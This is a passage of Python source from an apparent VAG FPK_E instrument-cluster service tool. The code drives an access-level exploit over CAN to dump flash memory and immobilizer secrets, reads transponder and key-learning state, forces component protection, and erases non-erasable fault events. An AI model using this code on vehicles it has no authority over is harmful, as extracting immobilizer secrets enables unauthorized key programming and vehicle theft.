            immo_passport = extract_fpke_immo_passport(dflash_bytes, cflash_bytes)
            immo_passport_path = out_dir / "immo_passport.json"
            atomic_write(immo_passport_path, (json.dumps(immo_passport, ensure_ascii=False, indent=2) + "\n").encode("utf-8"))

            prof = _resolve_link_profile(link)
            live_pn = str(sup.get("part_number") or getattr(link, "_last_ident_pn", "") or "").strip()
            live_sw = str(sup.get("sw_version") or getattr(link, "_last_ident_sw", "") or "").strip()
            eff_sw = (
                str(prof["name"])
                if (
                    str(prof["name"]) == "1711"
                    and getattr(link, "_stack_profile_verified", False)
                    and live_sw == "1703"
                )
                else live_sw
            )
            target_label = (
                f"VAG FPK_E ({live_pn} SW {eff_sw})"
                if live_pn and eff_sw
                else (f"VAG FPK_E ({live_pn})" if live_pn else prof["target_label"])
            )
            extra_section: dict[str, Any] | None = (
                {
                    **extra_read_meta,
                    **extra_info,
                    "idauth": idauth_info,
                    "output": str(extra_path),
                }
                if extra_info is not None
                else None
            )
            report: dict[str, Any] = {
                "target": target_label,
                "sw_profile": prof["name"],
                "officially_supported": bool(sup["verified"]),
                "support_warning": sup["warning"],
                "timestamp_utc": datetime.now(timezone.utc).isoformat(),
                "port": port,
                "interface": interface,
                "via_gateway": bool(via_gateway or bridged or link.via_gateway),
                "gateway_bridged": bool(bridged),
                "frame_delay_s": frame_delay,
                "can_only": True,
                "target_keys_used": False,
                "flash_writes": False,
                "ident": list(ident) if ident else [],
                "exploit": exploit_info,
                "idauth": idauth_info,
                "extra_area": extra_info,
                "extra": extra_section,
                "dflash": {
                    **dflash_read_meta,
                    "first_16": dflash_bytes[:16].hex(),
                    "last_16": dflash_bytes[-16:].hex(),
                    "output": str(dflash_path),
                },
                "secrets": secrets,
                **opt_results,
                "wall_s": round(time.monotonic() - started, 3),
                "session_dir": str(out_dir),
                "report_path": str(report_path),
                "immo_passport_path": str(immo_passport_path),
                "can_log": str(can_log_path),
            }
            atomic_write(report_path, (json.dumps(report, ensure_ascii=False, indent=2) + "\n").encode("utf-8"))
            reporter.success(
                tr("can.fpke.ecu_memory_read_wall_s_s_folder", wall_s=f"{report['wall_s']:.1f}", out_dir=out_dir)
            )
            return report
        finally:
            link.save_can_log(can_log_path)


def can_fpke_read_region(
    port: str,
    *,
    mode: str = "dflash",
    interface: str = "slcan",
    source: int | None = None,
    length: int | None = None,
    chunk_size: int = 500,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    use_stream: bool = False,
    blank_check_dflash: bool = False,
    idcode_hex: str | None = None,
    fd11_key_hex: str | None = None,
    output_path: Path | None = None,
    session_dir: Path | None = None,
    sw_profile: str | None = None,
    fallback_sw_profile: str | None = None,
    keep_open: bool = False,
    via_gateway: bool = False,
    gateway_bridge: bool = False,
    gateway_channel: int = 0,
    bus: Any | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Read one specific FPK_E memory region (`dflash`, `cflash`, `extra`, `uflash`, `bflash`, `direct`, or `known-key`).

    Note: `mode='dflash'` with `use_stream=False` follows the strict `audi-83a-keyless-can-access.md` specification:
    only vendor level 8 + UDS `0x23`, with NO `0x3D` writes and NO RAM applets.
    When `keep_open=True` (or when an active session link is already open), checks if vendor level 8 is already unlocked
    and only runs the level-8 exploit if needed.
    """
    from contitool.can.workflows import default_session_dir

    verify_fpke_self_tests()
    presets: dict[str, tuple[str, int, int, str]] = {
        "dflash": ("direct", FPKE_DFLASH_ADDR, FPKE_DFLASH_SIZE, "Dflash.bin"),
        "cflash": ("direct", FPKE_CFLASH_ADDR, FPKE_CFLASH_SIZE, "Cflash.bin"),
        "extra": ("bflash", FPKE_EXTRA_ADDR, FPKE_EXTRA_SIZE, "ExtraArea.bin"),
        "uflash": ("uflash", FPKE_UFLASH_ADDR, FPKE_UFLASH_SIZE, "Uflash.bin"),
        "bflash": ("bflash", FPKE_BFLASH_ADDR, FPKE_BFLASH_SIZE, "Bflash.bin"),
        "direct": ("direct", FPKE_DFLASH_ADDR if source is None else source, FPKE_DFLASH_SIZE if length is None else length, "Memory.bin"),
        "known-key": ("direct", FPKE_DFLASH_ADDR if source is None else source, FPKE_DFLASH_SIZE if length is None else length, "Dflash.bin"),
    }
    if mode not in presets:
        raise ValueError(f"Unsupported FPK_E read mode: {mode}")
    hw_mode, def_src, def_len, def_name = presets[mode]
    eff_source = def_src if source is None else source
    eff_length = def_len if length is None else length

    out_dir = session_dir or (output_path.parent if output_path is not None else default_session_dir(None, f"fpke_{mode}"))
    out_dir.mkdir(parents=True, exist_ok=True)
    bin_path = output_path or (out_dir / def_name)
    report_path = bin_path.with_suffix(".json")
    can_log_path = bin_path.with_suffix(".can.log")

    idcode_bytes = bytes.fromhex(idcode_hex) if idcode_hex else None
    if idcode_bytes is not None and len(idcode_bytes) != 16:
        raise ValueError("--idcode must contain exactly 16 bytes (32 hex chars)")

    started = time.monotonic()
    with _managed_fpke_session(
        port,
        interface=interface,
        log_path=out_dir / "can.jsonl",
        bus=bus,
        keep_open=keep_open and not via_gateway,
        via_gateway=via_gateway,
        gateway_bridge=gateway_bridge,
        gateway_channel=gateway_channel,
        needs_level8=(mode != "known-key"),
        sw_profile=sw_profile,
        fallback_sw_profile=fallback_sw_profile,
        reporter=reporter,
    ) as (link, bridged):
        eff_stream = use_stream and mode != "known-key" and (not via_gateway or bridged)
        eff_wake = min(wake_seconds, 2.0) if bridged else wake_seconds
        try:
            if mode == "known-key":
                if not fd11_key_hex:
                    raise ValueError("--fd11-key (16-byte hex) is required for known-key mode")
                key_bytes = bytes.fromhex(fd11_key_hex)
                link.start_keepalive()
                if eff_wake > 0 and not via_gateway:
                    time.sleep(eff_wake)
                reporter.step(1, 2, tr("can.fpke.standard_fd11_authentication"))
                fd11_id = fpke_authenticate_fd11(link, key_bytes, reporter=reporter)
                access_info: dict[str, Any] = {"exploit": False, "vendor_level": 6, "fd11_identifier": fd11_id}
            else:
                reporter.step(1, 2, tr("can.fpke.checking_level_8_can_access"))
                access_info = _ensure_session_with_profile_fallback(
                    link,
                    frame_delay=frame_delay,
                    wake_seconds=eff_wake,
                    reporter=reporter,
                )

            idauth_meta: dict[str, Any] | None = None
            idauth_unlocked = False
            needs_dflash_bc = (
                blank_check_dflash
                and mode != "known-key"
                and eff_source == FPKE_DFLASH_ADDR
                and eff_length == FPKE_DFLASH_SIZE
                and hw_mode == "direct"
            )
            eff_idcode = idcode_bytes
            if needs_dflash_bc and eff_idcode is None:
                extra_for_id, _ = _read_verified_extra_area(
                    link,
                    label="Extra Area (IDCODE)",
                    reporter=reporter,
                )
                eff_idcode = bytes(extra_for_id[0x50:0x60])
            if eff_idcode is not None:
                idst_before = fpke_read_memory_0x23(link, IDST_ADDR, 4)
                idst_after = fpke_idauth(link, eff_idcode)
                if idst_after != b"\x00\x00\x00\x00":
                    with contextlib.suppress(Exception):
                        fpke_idauth(link, b"\x00" * 16)
                    raise RuntimeError(f"IDCODE rejected by hardware IDAUTH: IDST={idst_after.hex()}")
                idauth_unlocked = True
                idauth_meta = {"idst_before": idst_before.hex(), "idst_after_idcode": idst_after.hex()}

            reporter.step(2, 2, tr(
                "can.fpke.reading_memory_0x_eff_source_eff_length",
                eff_source=f'{eff_source:08X}',
                eff_length=f'{eff_length:,}',
            ))
            try:
                if eff_source == FPKE_EXTRA_ADDR and eff_length >= 0x80 and hw_mode == "bflash":
                    data, read_meta = _read_verified_extra_area(
                        link,
                        length=eff_length,
                        label=mode.upper(),
                        reporter=reporter,
                    )
                elif eff_source == FPKE_DFLASH_ADDR and eff_length == FPKE_DFLASH_SIZE and hw_mode == "direct":
                    data, read_meta = _read_verified_dflash(
                        link,
                        chunk_size=chunk_size,
                        use_stream=eff_stream,
                        label=mode.upper(),
                        reporter=reporter,
                    )
                    if needs_dflash_bc and idauth_unlocked:
                        data = _apply_dflash_hardware_blank_check(
                            link,
                            data,
                            read_meta,
                            reporter=reporter,
                        )
                    else:
                        read_meta["blank_checked"] = False
                else:
                    data, read_meta = fpke_read_region_in_session(
                        link,
                        mode=hw_mode,
                        source=eff_source,
                        length=eff_length,
                        chunk_size=chunk_size,
                        use_stream=eff_stream,
                        label=mode.upper(),
                        reporter=reporter,
                    )
            finally:
                if idauth_unlocked and idauth_meta is not None:
                    idst_relock = b""
                    with contextlib.suppress(Exception):
                        idst_relock = fpke_idauth(link, b"\x00" * 16)
                    idauth_meta["idst_after_relock"] = idst_relock.hex()

            if eff_source == FPKE_EXTRA_ADDR and len(data) >= 0x80:
                validate_fpke_extra_area(data)

            atomic_write(bin_path, data)
            prof = _resolve_link_profile(link)
            sup = _check_fpke_link_support(link, reporter=reporter)
            report: dict[str, Any] = {
                "target": prof["target_label"],
                "sw_profile": prof["name"],
                "officially_supported": bool(sup["verified"]),
                "support_warning": sup["warning"],
                "timestamp_utc": datetime.now(timezone.utc).isoformat(),
                "port": port,
                "interface": interface,
                "via_gateway": bool(via_gateway or bridged or link.via_gateway),
                "gateway_bridged": bool(bridged),
                "mode": mode,
                "can_only": True,
                "target_keys_used": mode == "known-key",
                "flash_writes": False,
                "access": access_info,
                "read": read_meta,
                "idauth": idauth_meta,
                "wall_s": round(time.monotonic() - started, 3),
                "output": str(bin_path),
                "report_path": str(report_path),
                "can_log": str(can_log_path),
                "session_dir": str(out_dir),
            }
            if eff_source == FPKE_EXTRA_ADDR and len(data) == FPKE_EXTRA_SIZE:
                report["extra_analysis"] = analyze_fpke_extra_area(data)
            elif eff_source == FPKE_DFLASH_ADDR and len(data) == FPKE_DFLASH_SIZE:
                report["secrets"] = analyze_fpke_dflash(data)

            atomic_write(report_path, (json.dumps(report, ensure_ascii=False, indent=2) + "\n").encode("utf-8"))
            return report
        finally:
            link.save_can_log(can_log_path)


# ────────────────────────────── Cluster Diagnostic & Service Procedures ──────────────────────────────


def fpke_run_procedure(
    link: FpkeCanLink,
    proc_id: str,
    *,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Execute a diagnostic or bench procedure on `link` (keeping the CAN link open)."""
    link.start_keepalive()

    if proc_id == "ensure_level8":
        info = fpke_ensure_level8(link, frame_delay=frame_delay, wake_seconds=wake_seconds, reporter=reporter)
        reused = bool(info.get("reused_session"))
        msg = (
            tr("can.fpke.access_level_8_already_unlocked")
            if reused
            else tr("can.fpke.access_level_8_unlocked")
        )
        reporter.success(msg)
        return {"procedure": proc_id, "ok": True, "summary": msg, "details": info}

    if proc_id == "immo_status":
        from contitool.core.fpke import decode_fpke_02ee

        link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
        d_02ed = _read_coil_status(link)
        st_02ef = _read_coil_did(link, 0x02EF, 6)
        st_03de = _read_coil_did(link, 0x03DE, 2)
        st_02e0 = _read_coil_did(link, 0x02E0, 4)
        unavailable: list[str] = []
        try:
            st_02ee = _read_coil_did(link, 0x02EE, 8, timeout=1.5)
        except Exception as exc:
            reason = f"NRC 0x{exc.nrc:02X}" if isinstance(exc, UdsNegativeResponse) else type(exc).__name__
            unavailable.append(f"02EE ({reason})")
            d_02ee = None
        else:
            d_02ee = decode_fpke_02ee(st_02ee)

        mode_fam = d_02ed["life_state"]
        learned = d_02ed["learned_keys"]
        rem_keys = d_02ed["remaining_keys"]
        p_class_hex = d_02ed["power_class_hex"]
        cp_cnt = int.from_bytes(st_03de[:2], "big")
        lock_mins = list(st_02ef[:6])
        max_lock = max(lock_mins)
        mode_txt = {
            1: tr("can.fpke.virgin_mode"),
            2: tr("can.fpke.normal_mode"),
            3: tr("can.fpke.key_learning_mode"),
        }.get(mode_fam, tr("can.fpke.mode_mode_fam", mode_fam=mode_fam))
        lock_txt = (
            tr("can.fpke.lockout_timer_max_lock_min", max_lock=max_lock)
            if max_lock > 0
            else tr("can.fpke.no_lockouts")
        )
        pc_txt = f" • PowerClass: {p_class_hex}" if p_class_hex else ""
        msg = tr(
            "can.fpke.immobilizer_mode_txt_pc_txt_keys_learned",
            mode_txt=mode_txt,
            pc_txt=pc_txt,
            learned=learned,
            rem_keys=rem_keys,
            lock_txt=lock_txt,
        )
        if cp_cnt:
            msg += tr("can.fpke.cp_counter_cp_cnt", cp_cnt=cp_cnt)
        if unavailable:
            msg += " " + tr("can.coil.unavailable", fields=", ".join(unavailable))
        if unavailable or max_lock:
            reporter.warning(msg)
        else:
            reporter.info(msg)
        return {
            "procedure": proc_id,
            "ok": not unavailable,
            "unavailable": unavailable,
            "summary": msg,
            "mode_family": mode_fam,
            "power_class": d_02ed["power_class"],
            "power_class_hex": p_class_hex,
            "identity_counter": d_02ed["identity_counter"],
            "brand_id": d_02ed["brand_id"],
            "keyless_coded": d_02ed["keyless_coded"],
            "learned_keys": learned,
            "remaining_keys": rem_keys,
            "cp_counter": cp_cnt,
            "lockout_minutes": lock_mins,
            "challenge_r": st_02e0.hex().upper(),
            "slaves_02ee": d_02ee,
        }

    if proc_id == "read_dtc":
        from contitool.core import dtc as dtc_mod

        resp = link.request_uds(b"\x19\x02\xff", 0x59, timeout=3.0)
        if not dtc_mod.is_dtc_list_response(resp):
            raise UnexpectedUdsResponse(tr("can.ecus.incomplete_dtc_response"))
        active_dtcs: list[dict[str, Any]] = []
        stored_dtcs: list[dict[str, Any]] = []
        untested_count = 0
        # 59 02 <status_availability_mask> [DTC_hi DTC_mid DTC_lo status] * N
        for off in range(3, len(resp) - 3, 4):
            code = int.from_bytes(resp[off : off + 3], "big")
            status = resp[off + 3]
            grp = dtc_mod.group(status)
            if grp == "untested":
                untested_count += 1
                continue
            disp, desc = dtc_mod.describe_fpke(code)
            entry = {
                "code": f"0x{code:06X}",
                "code_int": code,
                "display": disp,
                "description": desc,
                "status": f"0x{status:02X}",
                "status_text": dtc_mod.status_text(status),
                "group": grp,
                "active": grp == "active",
            }
            if grp == "active":
                active_dtcs.append(entry)
            else:
                stored_dtcs.append(entry)

        dtcs = active_dtcs + stored_dtcs
        if dtcs:
            preview = "; ".join(f"{d['display']} — {d['description']}" for d in dtcs[:2])
            if len(dtcs) > 2:
                preview += tr("can.fpke.dtcs_count_more", dtcs_count=len(dtcs) - 2)
            msg = tr(
                "can.fpke.found_dtcs_count_fault_s_active_dtcs",
                dtcs_count=len(dtcs),
                active_dtcs_count=len(active_dtcs),
                stored_dtcs_count=len(stored_dtcs),
                preview=preview,
            )
            reporter.info(
                tr(
                    "can.fpke.found_dtcs_count_fault_s_active_dtcs_2",
                    dtcs_count=len(dtcs),
                    active_dtcs_count=len(active_dtcs),
                    stored_dtcs_count=len(stored_dtcs),
                )
            )
            for d in dtcs:
                state_lbl = tr("common.active") if d["active"] else tr("common.stored")
                reporter.info(f"  [{state_lbl}] {d['display']} — {d['description']}")
        else:
            msg = tr("can.fpke.no_trouble_codes_stored_unit")
            reporter.info(msg)
        return {
            "procedure": proc_id,
            "ok": True,
            "summary": msg,
            "dtcs": dtcs,
            "active_count": len(active_dtcs),
            "stored_count": len(stored_dtcs),
            "untested_count": untested_count,
        }

    if proc_id == "clear_dtc":
        link.request_uds(b"\x14\xff\xff\xff", 0x54, timeout=3.0)
        msg = tr("common.fault_codes_cleared")
        reporter.success(msg)
        return {"procedure": proc_id, "ok": True, "summary": msg}

    if proc_id == "reset_b2000":
        return fpke_reset_b2000(
            link,
            frame_delay=frame_delay,
            wake_seconds=wake_seconds,
            reporter=reporter,
        )

    if proc_id == "key_poll":
        link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
        missing: list[str] = []
        try:
            raw_id = _read_coil_did(link, 0x02E4, 4, timeout=3.5)[:4]
        except UdsNegativeResponse as exc:
            if exc.nrc == 0x22:
                # Real VAG MQB clusters return NRC 0x22 when no transponder is present in the LF coil.
                raw_id = bytes(4)
            else:
                missing.append(f"02E4 (NRC 0x{exc.nrc:02X})")
                raw_id = None
        except Exception as exc:
            missing.append(f"02E4 ({type(exc).__name__})")
            raw_id = None
        if raw_id is not None and raw_id not in (bytes(4), b"\xff" * 4):
            coil_id = raw_id.hex().upper()
            msg = tr("can.fpke.stock_lf_coil_transponder_id_coil_id", coil_id=coil_id)
            reporter.info(msg)
            return {"procedure": proc_id, "ok": True, "summary": msg, "coil_key_id": coil_id, "raw": coil_id.lower()}

        # A start acknowledgement alone says nothing about the presence of a key.
        r_res = b""
        try:
            r_start = link.request_uds(b"\x31\x01\x04\x3d\x00", 0x71, timeout=4.0)
            r_res = link.request_uds(b"\x31\x03\x04\x3d", 0x71, timeout=4.0)
        except Exception as exc:
            reason = f"NRC 0x{exc.nrc:02X}" if isinstance(exc, UdsNegativeResponse) else type(exc).__name__
            missing.append(f"043D ({reason})")
        else:
            if (
                not r_start.startswith(b"\x71\x01\x04\x3d")
                or not r_res.startswith(b"\x71\x03\x04\x3d")
                or len(r_res) <= 4
            ):
                missing.append("043D")
        if missing:
            msg = tr("can.coil.unavailable", fields=", ".join(missing))
            reporter.warning(msg)
            return {
                "procedure": proc_id,
                "ok": False,
                "summary": msg,
                "coil_key_id": None,
                "unavailable": missing,
                "raw": r_res.hex(),
            }
        tail = r_res[4:]
        if not any(tail):
            msg = tr("can.fpke.key_reader_polled_no_transponder_detected")
        else:
            msg = tr("can.fpke.key_reader_polled_response_tail", tail=tail.hex(' ').upper())
        reporter.info(msg)
        return {"procedure": proc_id, "ok": True, "summary": msg, "coil_key_id": None, "raw": r_res.hex()}

    if proc_id == "prog_precond":
        link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
        r_pre = link.request_uds(b"\x31\x01\x02\x03", 0x71, timeout=3.0)
        tail = r_pre[4:]
        msg = (
            tr("can.fpke.programming_preconditions_met_clear")
            if not tail or all(b == 0 for b in tail)
            else tr("can.fpke.programming_precondition_restrictions_tail", tail=tail.hex(' ').upper())
        )
        reporter.info(msg)
        return {"procedure": proc_id, "ok": True, "summary": msg, "raw": r_pre.hex()}

    if proc_id == "cp_activate":
        link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
        link.request_uds(bytes.fromhex("2f034803ff000000"), 0x6F, timeout=3.0)
        msg = tr("can.fpke.component_protection_forced_active")
        reporter.info(msg)
        return {"procedure": proc_id, "ok": True, "summary": msg}

    if proc_id == "ecu_reset":
        link.request_uds(b"\x11\x02", 0x51, timeout=2.0)
        link.level8_active = False
        msg = tr("can.fpke.reset_command_sent_unit_restarting")
        reporter.info(msg)
        return {"procedure": proc_id, "ok": True, "summary": msg}

    raise ValueError(f"Unknown FPK_E procedure: {proc_id}")


def _is_cluster_b2000_dtc_entry(entry: dict[str, Any]) -> bool:
    code_int = int(entry.get("code_int") or 0)
    disp = str(entry.get("display") or "").strip().upper()
    return (code_int >> 16) == 0xA0 or code_int == 0x0100E4 or disp.startswith("B2000")


def fpke_reset_b2000(
    link: FpkeCanLink,
    *,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    reset_after: bool = True,
    sw_profile: str | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Erase non-eraseable `B2000` fault events on `17 FPK_E` via Continental supplier DID `2E FD FF 02 <event_id> 00`."""
    prev_explicit = getattr(link, "_explicit_sw_profile", None)
    if sw_profile:
        norm_sw = sw_profile.strip().lower()
        link.sw_profile = norm_sw
        link._explicit_sw_profile = norm_sw
    try:
        link.start_keepalive()
        before_dtc = fpke_run_procedure(link, "read_dtc", reporter=NULL_REPORTER)
        before_b2000 = [d for d in before_dtc.get("dtcs", []) if _is_cluster_b2000_dtc_entry(d)]

        # 1. Clear all normal eraseable DTCs first so only non-eraseable B2000 slots remain in EEL 0x47..0x5E.
        with contextlib.suppress(Exception):
            link.request_uds(b"\x14\xff\xff\xff", 0x54, timeout=3.0)

        # 2. Ensure vendor level 8 and enter session 10 60 where DID 0xFDFF (ERS_vEraseEEC) is authorized.
        l8_info = fpke_ensure_level8(
            link,
            frame_delay=frame_delay,
            wake_seconds=wake_seconds,
            reporter=reporter,
        )
        _reenter_session_1060(link)

        # 3. Erase all FPK_E B2000 event IDs (0..7 self-test + 110/124 WFS5 0xA00000 + 167/188 0x0100E4).
        target_events = (0, 1, 2, 3, 4, 5, 6, 7, 110, 124, 167, 188)
        erased_events: list[int] = []
        try:
            for ev in target_events:
                reporter.check_cancelled()
                with contextlib.suppress(Exception):
                    link.request_uds(bytes([0x2E, 0xFD, 0xFF, 0x02, ev, 0x00]), 0x6E, timeout=2.0)
                    erased_events.append(ev)
        finally:
            with contextlib.suppress(Exception):
                link.request_uds(b"\x10\x03", 0x50, timeout=1.5)

        with contextlib.suppress(Exception):
            link.request_uds(b"\x14\xff\xff\xff", 0x54, timeout=3.0)

        bus_mod = str(getattr(getattr(getattr(link, "bus", None), "__class__", None), "__module__", "") or "")
        link_mod = str(getattr(getattr(link, "__class__", None), "__module__", "") or "")
        is_test_bus = bus_mod.startswith("test") or link_mod.startswith("test")

        if reset_after:
            reset_sent = False
            with contextlib.suppress(Exception):
                link.request_uds(b"\x11\x02", 0x51, timeout=2.0)
                reset_sent = True
            if not reset_sent:
                with contextlib.suppress(Exception):
                    link.request_uds(b"\x11\x01", 0x51, timeout=2.0)
            link.level8_active = False
            time.sleep(0.02 if is_test_bus else 1.8)
            with contextlib.suppress(Exception):
                link.request_uds(b"\x10\x03", 0x50, timeout=2.5)

        try:
            after_dtc = fpke_run_procedure(link, "read_dtc", reporter=NULL_REPORTER)
        except Exception:
            if not reset_after:
                raise
            time.sleep(0.02 if is_test_bus else 1.2)
            with contextlib.suppress(Exception):
                link.request_uds(b"\x10\x03", 0x50, timeout=2.5)
            after_dtc = fpke_run_procedure(link, "read_dtc", reporter=NULL_REPORTER)
        after_all = list(after_dtc.get("dtcs") or [])
        after_b2000 = [d for d in after_all if _is_cluster_b2000_dtc_entry(d)]

        if not after_b2000:
            msg = tr("can.fpke.b2000_faults_cleared_verified", count=len(before_b2000))
            reporter.success(msg)
        elif any(int(d.get("code_int") or 0) == 0xA00044 for d in after_b2000):
            msg = tr("can.fpke.b2000_speaker_fault_reasserted_after_reset")
            reporter.warning(msg)
        else:
            rem_codes = ", ".join(f"{d['display']} ({d['code']})" for d in after_b2000)
            msg = tr("can.fpke.b2000_remaining_after_reset", codes=rem_codes)
            reporter.warning(msg)

        return {
            "procedure": "reset_b2000",
            "ok": not after_b2000,
            "summary": msg,
            "before_b2000": before_b2000,
            "after_b2000": after_b2000,
            "dtcs": after_all,
            "erased_event_ids": erased_events,
            "sw_profile": l8_info.get("sw_profile"),
        }
    finally:
        if sw_profile:
            link._explicit_sw_profile = prev_explicit


def can_fpke_reset_b2000(
    port: str,
    *,
    interface: str = "slcan",
    via_gateway: bool = False,
    gateway_bridge: bool = False,
    gateway_channel: int = 0,
    keep_open: bool = True,
    reset_after: bool = True,
    sw_profile: str | None = None,
    frame_delay: float = FPKE_DEFAULT_FRAME_DELAY,
    wake_seconds: float = 4.0,
    bus: Any | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Open or reuse an `FPK_E` CAN session (including J533 bridge when `via_gateway=True`) and erase `B2000` faults."""
    return can_fpke_run_level8_action(
        port,
        lambda lnk, rep: fpke_reset_b2000(
            lnk,
            frame_delay=frame_delay,
            wake_seconds=wake_seconds,
            reset_after=reset_after,
            sw_profile=sw_profile,
            reporter=rep,
        ),
        interface=interface,
        via_gateway=via_gateway,
        gateway_bridge=gateway_bridge,
        gateway_channel=gateway_channel,
        keep_open=keep_open,
        bus=bus,
        reporter=reporter,
    )


# ────────────────────────────── Stock LF Coil Key Learning Procedures ──────────────────────────────


def _read_coil_did(link: FpkeCanLink, did: int, minimum: int, timeout: float = 2.0) -> bytes:
    echo = did.to_bytes(2, "big")
    reply = link.request_uds(b"\x22" + echo, 0x62, timeout=timeout)
    if reply[:3] != b"\x62" + echo or len(reply) < 3 + minimum:
        raise RuntimeError(tr("can.coil.invalid_reply", did=f"{did:04X}"))
    return reply[3:]


def _read_coil_status(link: FpkeCanLink) -> dict[str, Any]:
    from contitool.core.fpke import decode_fpke_02ed

    raw = _read_coil_did(link, 0x02ED, 10)
    status = decode_fpke_02ed(raw)
    if (
        status["life_state"] not in (1, 2, 3)
        or status["learned_keys"] + status["remaining_keys"] > 8
        or (raw[5] and raw[6] and raw[5] != raw[6])
    ):
        raise RuntimeError(tr("can.coil.invalid_reply", did="02ED"))
    return status


def _enter_coil_session_1003(link: FpkeCanLink, *, timeout: float = 2.0) -> None:
    """Enter UDS `10 03` for LF coil operations, waking a sleeping solo-bench cluster on `TimeoutError` (#462)."""
    if not getattr(link, "via_gateway", False):
        start_ka = getattr(link, "start_keepalive", None)
        if callable(start_ka):
            start_ka()
    try:
        link.request_uds(b"\x10\x03", 0x50, timeout=timeout)
    except TimeoutError:
        if getattr(link, "via_gateway", False):
            raise
        bus_mod = str(getattr(getattr(getattr(link, "bus", None), "__class__", None), "__module__", "") or "")
        link_mod = str(getattr(getattr(link, "__class__", None), "__module__", "") or "")
        is_test_bus = bus_mod.startswith("test") or link_mod.startswith("test")
        send_fn = getattr(link, "send_frame", None)
        kl15_fn = getattr(link, "send_kl15_frame", None)
        for _ in range(3):
            with contextlib.suppress(Exception):
                if callable(send_fn):
                    send_fn(FPKE_NM_WAKE_ID, FPKE_NM_WAKE_DATA, extended=True)
                if callable(kl15_fn):
                    kl15_fn(kl15=True)
            if not is_test_bus:
                time.sleep(0.05)
        if not is_test_bus:
            time.sleep(0.55)
        drain_fn = getattr(link, "drain_rx", None)
        if callable(drain_fn):
            with contextlib.suppress(Exception):
                drain_fn(quick=True)
        link.request_uds(b"\x10\x03", 0x50, timeout=timeout)


def fpke_coil_poll_transponder(
    link: FpkeCanLink,
    *,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Read live immobilizer state (`02ED`, `02EF`, `02E0`, `02EE`), coil transponder ID (`02E4`), and learned key IDs (`02E5..02EC`)."""
    from contitool.core.fpke import decode_fpke_02ee

    unavailable: list[str] = []
    nrc_by_did: dict[int, int] = {}

    def optional(did: int, minimum: int, timeout: float) -> bytes | None:
        try:
            return _read_coil_did(link, did, minimum, timeout)
        except Exception as exc:
            if isinstance(exc, UdsNegativeResponse):
                nrc_by_did[did] = exc.nrc
            # Do not publish payloads or conflate a timeout with an empty slot.
            reason = f"NRC 0x{exc.nrc:02X}" if isinstance(exc, UdsNegativeResponse) else type(exc).__name__
            unavailable.append(f"{did:04X} ({reason})")
            return None

    _enter_coil_session_1003(link, timeout=2.0)
    d_02ed = _read_coil_status(link)
    st_02ef = _read_coil_did(link, 0x02EF, 6)
    st_02e0 = _read_coil_did(link, 0x02E0, 4)
    st_02ee = optional(0x02EE, 8, 3.5)

    d_02ee = decode_fpke_02ee(st_02ee) if st_02ee else None
    mode_fam = int(d_02ed["life_state"])
    learned = int(d_02ed["learned_keys"])
    rem_keys = int(d_02ed["remaining_keys"])
    lock_mins = list(st_02ef[:6])

    coil_key_id: str | None = None
    coil_key_raw_hex: str | None = None
    r_02e4: bytes | None = None
    try:
        r_02e4 = _read_coil_did(link, 0x02E4, 4, timeout=3.5)
    except UdsNegativeResponse as exc:
        if exc.nrc == 0x22:
            # Real VAG MQB clusters return NRC 0x22 (conditionsNotCorrect) on 22 02E4 when no key is in the coil.
            r_02e4 = b"\x00\x00\x00\x00"
        else:
            unavailable.append(f"02E4 (NRC 0x{exc.nrc:02X})")
    except Exception as exc:
        unavailable.append(f"02E4 ({type(exc).__name__})")
    if r_02e4 is not None and r_02e4[:4] not in (b"\x00" * 4, b"\xff" * 4):
        coil_key_id = r_02e4[:4].hex().upper()
        coil_key_raw_hex = r_02e4[:4][::-1].hex().upper()

    learned_key_ids: list[str] = []
    key_ids_nrc22 = False
    for k in range(learned):
        did_k = 0x02E5 + k
        rk = optional(did_k, 4, 1.5)
        if rk is not None:
            learned_key_ids.append(rk[:4].hex().upper())
        elif nrc_by_did.get(did_k) == 0x22:
            key_ids_nrc22 = True
    list_complete = valid_key_ids(learned_key_ids, learned)

    # Status and ID are observed at different times. Never join a previous
    # key's "known" status to an unlisted ID as if both readings were simultaneous.
    # (Conversely, 02E4 can still cache a learned key ID while 02EE reports no live chip.)
    listed = bool(coil_key_id and list_complete and coil_key_id in learned_key_ids)
    if d_02ee and coil_key_id and list_complete and d_02ee["transponder_known"] and not listed:
        unavailable.append("02EE / 02E4")
        d_02ee = None
    tp_known = listed
    tp_locked = bool(d_02ee.get("transponder_locked")) if d_02ee else False
    tp_var_ok = bool(d_02ee.get("transponder_var_ok")) if d_02ee else False
    tp_own_unlisted = bool(list_complete and coil_key_id and tp_locked and tp_var_ok and not tp_known)

    mode_txt = {
        1: tr("can.fpke.virgin_0"),
        2: tr("can.fpke.normal_1_2"),
        3: tr("can.fpke.key_learning_3_5"),
    }.get(mode_fam, tr("can.fpke.mode_mode_fam", mode_fam=mode_fam))
    if coil_key_id:
        if tp_known:
            state_tag = tr("can.fpke.known_learned")
        elif tp_own_unlisted:
            state_tag = tr("can.fpke.own_locked_unlisted")
        elif tp_locked and not tp_var_ok:
            state_tag = tr("can.fpke.locked_another_vehicle_used")
        elif d_02ee is not None and not tp_locked:
            state_tag = tr("can.fpke.blank_unlocked")
        else:
            state_tag = ""
        coil_txt = (
            tr("can.fpke.chip_coil_coil_key_id_state_tag", coil_key_id=coil_key_id, state_tag=state_tag)
            if state_tag
            else tr("can.fpke.chip_coil_coil_key_id", coil_key_id=coil_key_id)
        )
    elif r_02e4 is None:
        coil_txt = tr("can.coil.unreadable_id")
    else:
        coil_txt = tr("can.fpke.no_chip_detected_coil")
    msg = tr(
        "can.fpke.lf_coil_coil_txt_mode_mode_txt",
        coil_txt=coil_txt,
        mode_txt=mode_txt,
        learned=learned,
